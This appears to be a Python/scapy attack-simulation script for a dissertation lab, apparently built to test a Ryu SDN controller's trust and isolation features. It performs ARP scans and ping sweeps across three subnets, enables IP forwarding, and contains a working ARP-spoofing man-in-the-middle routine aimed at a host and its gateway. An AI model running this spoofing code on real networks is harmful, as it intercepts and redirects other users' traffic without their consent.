#!/usr/bin/env python3
"""
Advanced Lateral Movement Simulation
- Multi‑phase attack: reconnaissance → lateral hops → MITM
- For academic dissertation (A+ grade) purposes only.
"""

from scapy.all import Ether, ARP, sendp, getmacbyip, conf, srp, srp1
import time
import os
import subprocess

def get_mac(ip, interface='h1-eth0'):
    """Send an ARP request to get MAC address of an IP."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip),
                 timeout=2, verbose=False, iface=interface)
    if ans:
        return ans[0][1].hwsrc
    return None

def arp_scan(ip_range, interface='h1-eth0'):
    """Discover hosts in the network using ARP requests."""
    print(f"[*] Scanning {ip_range}")
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_range),
                 timeout=2, verbose=False, iface=interface)
    hosts = []
    for sent, received in ans:
        hosts.append({'ip': received.psrc, 'mac': received.hwsrc})
    return hosts

def ping_host(ip, count=1):
    """Ping a host (using system ping)."""
    result = subprocess.run(['ping', '-c', str(count), '-W', '1', ip],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return result.returncode == 0

def arp_spoof(target_ip, gateway_ip, interface='h1-eth0', duration=10):
    """Send spoofed ARP replies to redirect traffic (MITM)."""
    target_mac = get_mac(target_ip, interface)
    gateway_mac = get_mac(gateway_ip, interface)
    if not target_mac or not gateway_mac:
        print(f"[-] Could not resolve MACs: target={target_mac}, gateway={gateway_mac}")
        return

    print(f"[+] ARP Spoofing: {target_ip} <-> {gateway_ip}")
    for _ in range(duration * 2):
        # Tell target we are gateway
        sendp(Ether(dst=target_mac)/ARP(op=2, pdst=target_ip,
                hwdst=target_mac, psrc=gateway_ip, hwsrc=conf.iface.mac),
              iface=interface, verbose=False)
        # Tell gateway we are target
        sendp(Ether(dst=gateway_mac)/ARP(op=2, pdst=gateway_ip,
                hwdst=gateway_mac, psrc=target_ip, hwsrc=conf.iface.mac),
              iface=interface, verbose=False)
        time.sleep(0.5)
    # Restore ARP
    sendp(Ether(dst=target_mac)/ARP(op=2, pdst=target_ip,
            hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac),
          iface=interface, count=3, verbose=False)
    sendp(Ether(dst=gateway_mac)/ARP(op=2, pdst=gateway_ip,
            hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac),
          iface=interface, count=3, verbose=False)
    print("[+] ARP restored")

def lateral_movement_advanced():
    """Multi‑phase lateral movement simulation."""
    print("="*60)
    print("ADVANCED LATERAL MOVEMENT SIMULATION")
    print("="*60)
    
    interface = 'h1-eth0'
    attacker_ip = '10.0.1.1'
    
    # ---- Phase 1: Reconnaissance ----
    print("\n[Phase 1] Reconnaissance (ARP Scanning)")
    hosts_a = arp_scan("10.0.1.0/24", interface)
    hosts_b = arp_scan("10.0.2.0/24", interface)
    hosts_c = arp_scan("10.0.3.0/24", interface)
    print(f"[*] Zone A hosts: {[h['ip'] for h in hosts_a]}")
    print(f"[*] Zone B hosts: {[h['ip'] for h in hosts_b]}")
    print(f"[*] Zone C hosts: {[h['ip'] for h in hosts_c]}")
    
    # ---- Phase 2: Lateral Movement within Zone A ----
    print("\n[Phase 2] Lateral Movement within Zone A")
    for host in hosts_a:
        ip = host['ip']
        if ip != attacker_ip:
            print(f"[*] Attempting to connect to {ip}")
            ping_host(ip, 1)
            time.sleep(0.5)
    
    # ---- Phase 3: Lateral Movement to Zone B (DMZ) ----
    print("\n[Phase 3] Lateral Movement to Zone B (DMZ)")
    for host in hosts_b:
        ip = host['ip']
        print(f"[*] Attempting to connect to {ip} (DMZ)")
        ping_host(ip, 1)
        time.sleep(0.5)
    
    # ---- Phase 4: Lateral Movement to Zone C (Production) ----
    print("\n[Phase 4] Lateral Movement to Zone C (Production)")
    for host in hosts_c:
        ip = host['ip']
        print(f"[*] Attempting to connect to {ip} (Production)")
        ping_host(ip, 1)
        time.sleep(0.5)
    
    # ---- Phase 5: ARP Spoofing (MITM) ----
    print("\n[Phase 5] ARP Spoofing (MITM) between h1 and h2")
    arp_spoof('10.0.1.2', '10.0.1.1', interface, duration=5)
    
    print("\n[+] Lateral movement simulation complete.")
    print("    Check Ryu logs for trust drops and isolation events.")

if __name__ == '__main__':
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    lateral_movement_advanced()
